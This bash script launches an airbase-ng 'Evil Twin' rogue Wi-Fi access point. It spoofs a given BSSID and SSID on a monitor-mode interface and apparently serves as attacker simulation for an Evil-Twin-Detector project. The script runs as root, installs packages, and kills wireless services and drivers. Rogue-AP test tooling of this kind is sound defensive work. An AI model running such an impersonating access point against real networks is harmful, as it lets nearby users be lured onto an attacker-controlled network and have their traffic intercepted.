#!/bin/bash
set -euo pipefail

EVIL_BSSID=${1:-7c:c3:a1:a8:0b:60}
SSID=${2:-Iliadis}
CHANNEL=${CHANNEL:-6}
LOG_PATH=${LOG_PATH:-/root/Evil-Twin-Detector/airbase_evil.log}
WIFI_IFACE="${WIFI_IFACE:-wlan0}"
read -ra EXTRA <<< "${AIRBASE_ARGS:-}" # extra airbase-ng options, e.g. "-I 102" for a tuned attacker
export DEBIAN_FRONTEND=noninteractive

if ! command -v airbase-ng >/dev/null 2>&1; then
    echo "[*] airbase-ng is missing; installing aircrack-ng..."
    apt-get update >/dev/null 2>&1
    apt-get install -yq aircrack-ng >/dev/null 2>&1
fi

echo "[*] Tearing down interfaces..."
killall airbase-ng hostapd wpa_supplicant 2>/dev/null || true
rfkill unblock all 2>/dev/null || true
ifconfig "$WIFI_IFACE" down || true

echo "[*] Resetting kernel drivers..."
rmmod ath9k 2>/dev/null || true
modprobe ath9k
sleep 2

echo "[*] Switching $WIFI_IFACE to monitor mode for airbase-ng..."
ifconfig "$WIFI_IFACE" down || true
iw dev "$WIFI_IFACE" set type monitor 2>/dev/null || true
ifconfig "$WIFI_IFACE" up
iw dev "$WIFI_IFACE" set channel "$CHANNEL" 2>/dev/null || true

echo "[*] Starting airbase-ng Evil Twin as $EVIL_BSSID / SSID $SSID on channel $CHANNEL..."
nohup airbase-ng -a "$EVIL_BSSID" --essid "$SSID" -c "$CHANNEL" "${EXTRA[@]}" "$WIFI_IFACE" > "$LOG_PATH" 2>&1 < /dev/null &
sleep 3

if pgrep -af airbase-ng >/dev/null; then
    pgrep -af airbase-ng
    echo "[+] airbase-ng Evil Twin AP is broadcasting as $EVIL_BSSID."
else
    echo "[-] airbase-ng did not stay running. Recent log:"
    tail -40 "$LOG_PATH" || true
    exit 1
fi
